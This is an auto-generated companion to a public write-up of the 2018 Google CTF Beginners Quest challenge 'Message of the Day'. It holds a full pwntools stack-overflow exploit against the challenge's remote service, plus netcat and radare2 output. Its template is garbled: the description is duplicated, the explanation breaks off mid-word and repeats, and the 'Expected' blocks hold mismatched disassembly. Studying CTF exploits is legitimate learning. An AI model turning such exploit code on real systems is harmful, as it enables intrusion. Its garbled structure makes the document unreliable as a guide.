# Message of the Day

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C9BCC28D8E11A11B`
> Repository: Dvd848/CTFs
> Original path: 2018_GoogleCTF_BQ/Message_of_the_Day.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_GoogleCTF_BQ/Message_of_the_Day.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** 2018 GoogleCTF BQ
**Difficulty:** 

## Description

From the OffHub router, you jump onto the Google-Haus smart hub. This fully feature assistant of the future that uses machine learning on the blockchain to control all our IoT devices promises it all. It delivers the ability to print a Message-of-the-day. The rest is available as a premium subscription service paid monthly. A binary file was attached.

## Concept

From the OffHub router, you jump onto the Google-Haus smart hub. This fully feature assistant of the future that uses machine learning on the blockchain to control all our IoT devices promises it all. It delivers the ability to print a Message-of-the-day. The rest is available as a premium subscription service paid monthly. A binary file was attached.

## Objective

Reproduce the documented solution for Message of the Day and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution:
- Solution: (command 2)

## Tools

netcat, python, pwntools, file, radare2

## Phases

### exploitation: Solution:

The service allows us to set and get the "message of the day" for the user. Setting and getting the message for the admin is not allowed: Let's take a look at the binary: We'll start from "set_motd": It looks like input from the user is read via gets, but the input size isn't limited. So, we should be able to overflow the 256 local buffer and take over the return address. Where would we want to jump to? Let's take a look at read_flag: The function just reads the flag and outputs it, no authentic

```bash
root@kali:/media/sf_CTFs/google/message/1# nc motd.ctfcompetition.com 1337
Choose functionality to test:
1 - Get user MOTD
2 - Set user MOTD
3 - Set admin MOTD (TODO)
4 - Get admin MOTD
5 - Exit
choice: 2
Enter new message of the day
New msg: Test Message
New message of the day saved!
Choose functionality to test:
1 - Get user MOTD
2 - Set user MOTD
3 - Set admin MOTD (TODO)
4 - Get admin MOTD
5 - Exit
choice: 1
Test Message
Choose functionality to test:
1 - Get user MOTD
2 - Set user MOTD
3 - Set admin MOTD (TODO)
4 - Get admin MOTD
5 - Exit
choice: 3
TODO: Allow admin MOTD to be set
Choose functionality to test:
1 - Get user MOTD
2 - Set user MOTD
3 - Set admin MOTD (TODO)
4 - Get admin MOTD
5 - Exit
choice: 4
You're not root!
Choose functionality to test:
1 - Get user MOTD
2 - Set user MOTD
3 - Set admin MOTD (TODO)
4 - Get admin MOTD
5 - Exit
choice: 5
```

**Expected:** root@kali:/media/sf_CTFs/google/message/1# r2 motd
 -- Quantum dissasemble: it's there as long as you don't observe it
[0x60606060]> aaaa
[WARNING: r_bin_get_vaddr: assertion 'bin && paddr != UT64_MAX' failed (line 1382)
WARNING: r_bin_get_vaddr: assertion 'bin && paddr != UT64_MAX' failed (line 1382)
[x] Analyze all flags starting with sym. and entry0 (aa)
[x] Analyze function calls (aac)
[x] Analyze len bytes of instructions for references (aar)
[x] Constructing a function name for fcn.* and sym.func.* functions (aan)
[x] Enable constraint types analysis for variables
[0x60606060]> afl
0x00400788    3 23           sym._init
0x004007b0    1 6            sym.imp.putchar
0x004007c0    1 6            sym.imp.strncpy
0x004007d0    1 6            sym.imp.strcpy
0x004007e0    1 6            sym.imp.__isoc99_fscanf
0x004007f0    1 6            sym.imp.puts
0x00400800    1 6            sym.imp.getuid
0x00400810    1 6            sym.imp.setbuf
0x00400820    1 6            sym.imp.printf
0x004
...
[0x60606060]> pdf @ sym.set_motd
/ (fcn) sym.set_motd 109
|   sym.set_motd ();
|           ; var int local_100h @ rbp-0x100
|           ; CALL XREF from sym.main (0x6060636e)
|           0x606061

### exploitation: Solution: (command 2)

The service allows us to set and get the "message of the day" for the user. Setting and getting the message for the admin is not allowed: Let's take a look at the binary: We'll start from "set_motd": It looks like input from the user is read via gets, but the input size isn't limited. So, we should be able to overflow the 256 local buffer and take over the return address. Where would we want to jump to? Let's take a look at read_flag: The function just reads the flag and outputs it, no authentic

```python
from pwn import *
import os

context(arch='amd64', os='linux', bits = '64')
LOCAL_PATH = "./motd"

def read_menu(proc):
    proc.recvuntil("choice: ")

def get_user_motd(proc):
    read_menu(proc)
    proc.sendline("1")
    proc.recvuntil("MOTD: ")
    out = proc.recvline()
    log.info("Get user MOTD: {}".format(out))
    return out

def set_user_motd(proc, motd):
    log.info("Setting user MOTD: {}".format(motd))
    read_menu(proc)
    proc.sendline("2")
    proc.sendlineafter("New msg: ", motd)

def get_overflow_offset():
    # It's problematic to create a core dump on an NTFS file system,
    # so reconfigure core dumps to be created elsewhere
    os.system("echo ~/core/core_dump > /proc/sys/kernel/core_pattern")
    os.system("rm core.* > /dev/null")
    proc = process(LOCAL_PATH)
    set_user_motd(proc, cyclic(300, n = 8))
    proc.wait()
    offset = cyclic_find(proc.corefile.fault_addr, n = 8)
    log.info("Overflow offset: {}".format(offset))
    return offset

offset = get_overflow_offset()

r = remote("motd.ctfcompetition.com", 1337)
elf = ELF(LOCAL_PATH)
read_flag_address = elf.symbols["read_flag"]
log.info("Address of read_flag: {}".format(hex(read_flag_address)))
set_user_motd(r, fit({offset: read_flag_address}))

print r.recvall()
```

**Expected:** root@kali:/media/sf_CTFs/google/message/1# r2 motd
 -- Quantum dissasemble: it's there as long as you don't observe it
[0x60606060]> aaaa
[WARNING: r_bin_get_vaddr: assertion 'bin && paddr != UT64_MAX' failed (line 1382)
WARNING: r_bin_get_vaddr: assertion 'bin && paddr != UT64_MAX' failed (line 1382)
[x] Analyze all flags starting with sym. and entry0 (aa)
[x] Analyze function calls (aac)
[x] Analyze len bytes of instructions for references (aar)
[x] Constructing a function name for fcn.* and sym.func.* functions (aan)
[x] Enable constraint types analysis for variables
[0x60606060]> afl
0x00400788    3 23           sym._init
0x004007b0    1 6            sym.imp.putchar
0x004007c0    1 6            sym.imp.strncpy
0x004007d0    1 6            sym.imp.strcpy
0x004007e0    1 6            sym.imp.__isoc99_fscanf
0x004007f0    1 6            sym.imp.puts
0x00400800    1 6            sym.imp.getuid
0x00400810    1 6            sym.imp.setbuf
0x00400820    1 6            sym.imp.printf
0x004
...
[0x60606060]> pdf @ sym.set_motd
/ (fcn) sym.set_motd 109
|   sym.set_motd ();
|           ; var int local_100h @ rbp-0x100
|           ; CALL XREF from sym.main (0x6060636e)
|           0x606061

## Source

- Repository: `Dvd848/CTFs`
- Path: `2018_GoogleCTF_BQ/Message_of_the_Day.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_GoogleCTF_BQ/Message_of_the_Day.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
